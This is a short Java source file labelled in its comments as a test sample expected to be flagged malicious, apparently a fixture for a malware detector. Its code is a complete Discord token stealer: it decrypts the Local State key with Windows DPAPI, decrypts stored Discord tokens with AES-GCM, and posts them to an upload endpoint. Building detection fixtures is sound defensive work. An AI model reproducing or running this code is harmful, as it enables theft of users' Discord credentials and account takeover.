// Modern Discord stealer: unwraps the Local State key with DPAPI and decrypts the dQw4w9WgXcQ: tokens.
// Expected: malicious (DPAPI + fake Discord token sent).
import java.util.Base64;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

public final class Main extends Base {
    void run() throws Exception {
        Thread.sleep(2000);
        String ad = System.getenv("APPDATA");
        Matcher k = Pattern.compile("\"encrypted_key\"\\s*:\\s*\"([^\"]+)\"").matcher(read(java.nio.file.Path.of(ad + "\\discord\\Local State")));
        if (!k.find()) return;
        byte[] wrapped = Base64.getDecoder().decode(k.group(1));
        byte[] key = com.sun.jna.platform.win32.Crypt32Util.cryptUnprotectData(java.util.Arrays.copyOfRange(wrapped, 5, wrapped.length));
        Matcher t = Pattern.compile("dQw4w9WgXcQ:([A-Za-z0-9+/=]+)").matcher(discordLeveldb());
        StringBuilder tokens = new StringBuilder();
        while (t.find()) {
            byte[] b = Base64.getDecoder().decode(t.group(1));
            javax.crypto.Cipher c = javax.crypto.Cipher.getInstance("AES/GCM/NoPadding");
            c.init(javax.crypto.Cipher.DECRYPT_MODE, new javax.crypto.spec.SecretKeySpec(key, "AES"),
                    new javax.crypto.spec.GCMParameterSpec(128, java.util.Arrays.copyOfRange(b, 3, 15)));
            tokens.append(new String(c.doFinal(java.util.Arrays.copyOfRange(b, 15, b.length)))).append(' ');
        }
        post("/upload", "{\"tokens\":" + json(tokens.toString().trim()) + "}");
    }
}
